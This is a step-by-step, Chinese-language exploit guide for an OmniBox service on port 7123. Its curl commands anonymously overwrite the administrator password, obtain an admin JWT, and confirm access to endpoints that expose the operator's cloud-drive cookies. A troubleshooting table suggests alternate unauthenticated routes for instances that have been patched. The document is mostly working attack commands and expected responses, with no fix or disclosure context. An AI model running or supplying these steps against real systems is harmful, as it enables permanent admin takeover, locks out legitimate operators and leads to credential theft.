# OmniBox :7123 匿名重置管理员口令 → 管理员 JWT 接管（可复现）

## 0. 前置条件
- 目标 OmniBox 服务可达，默认监听 7123。
- 零 Cookie、零 Authorization、零账号。
- 建议加 `--noproxy '*'`（本机有系统代理时否则可能落到别的出口或被代理页污染判据）。

## 1. 指纹（可选）
```bash
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' http://<TARGET>:7123/
curl -sS --noproxy '*' http://<TARGET>:7123/api/site | head -c 300
# 典型回包是 {"code":200,"message":...,"data":...} 的统一 JSON 信封
```

## 2. 匿名覆盖管理员口令（核心漏洞点）
```bash
curl -sS --noproxy '*' -X POST \
  -H 'Content-Type: application/json' \
  -d '{"password":"<NEW_PWD>"}' \
  http://<TARGET>:7123/api/settings/security -w '\nHTTP %{http_code}\n'
```
命中判据：
```
HTTP/1.1 200 OK
{"code":200,"message":"安全设置更新成功","data":null,"success":true}
```
`<NEW_PWD>` 由攻击者自选，不依赖任何已知口令。

## 3. 换管理员 JWT
```bash
curl -sS --noproxy '*' -X POST \
  -H 'Content-Type: application/json' \
  -d '{"password":"<NEW_PWD>"}' \
  http://<TARGET>:7123/api/auth/login
```
命中判据：
```
HTTP/1.1 200 OK
{"code":200,"message":"登录成功",
 "data":{"token":"<HS256 JWT>","expiresAt":"2036-11-10T08:41:57+08:00"},
 "success":true}
```
注意登录体**只有 password 字段，不需要用户名**。

## 4. 证明管理员权限真实可用
```bash
TOKEN='<上一步 data.token>'
for p in /api/cloud-auth /api/site /api/network-proxy /api/drive-manage \
         /api/settings/tvbox-token /api/pancheck/config; do
  printf '%-32s %s\n' "$p" \
    "$(curl -sS -o /dev/null -w '%{http_code}' --noproxy '*' \
        -H "Authorization: Bearer $TOKEN" http://<TARGET>:7123$p)"
done
```
`/api/cloud-auth` 会回显运营方第三方网盘凭据（`data.quark.cookie`、`data.baidu.cookie`），是最直接的接管证据。

## 5. 阴性对照（必须做，否则无法归因）
```bash
curl -sS --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{"password":"admin"}' http://<TARGET>:7123/api/auth/login -w '\nHTTP %{http_code}\n'
# 期望：HTTP 401 + 「密码错误」——证明旧口令已失效，口令确被第 2 步覆盖
```

## 6. 失败与排查
| 现象 | 原因 | 处置 |
|---|---|---|
| 第 2 步 404 | 反代改写了 /api 前缀或版本不同 | 遍历 `/api/settings/*`、`/api/admin/settings`，或从前端 bundle 提取真实路由 |
| 第 2 步 200 但 code!=200 | 口令策略拒绝（长度/复杂度） | 换 ≥12 位大小写+数字+符号 |
| 第 2 步 401/403 | 该实例已补路由级鉴权 | 改走「已登录会话内改密」或其它未挂鉴权的 settings 子路由 |
| 第 3 步 401 | 第 2 步未真正写库 | 检查 settings/security 回包 message，确认不是「无需更新」类软失败 |
| 200 但 body 是代理 HTML | 走了系统代理 | 加 `--noproxy '*'` |

## 7. 影响面
单请求匿名改密即构成永久管理员接管（原管理员被锁在门外），可读取运营方网盘 cookie、站点/代理/驱动配置、tvbox token 等管理面数据。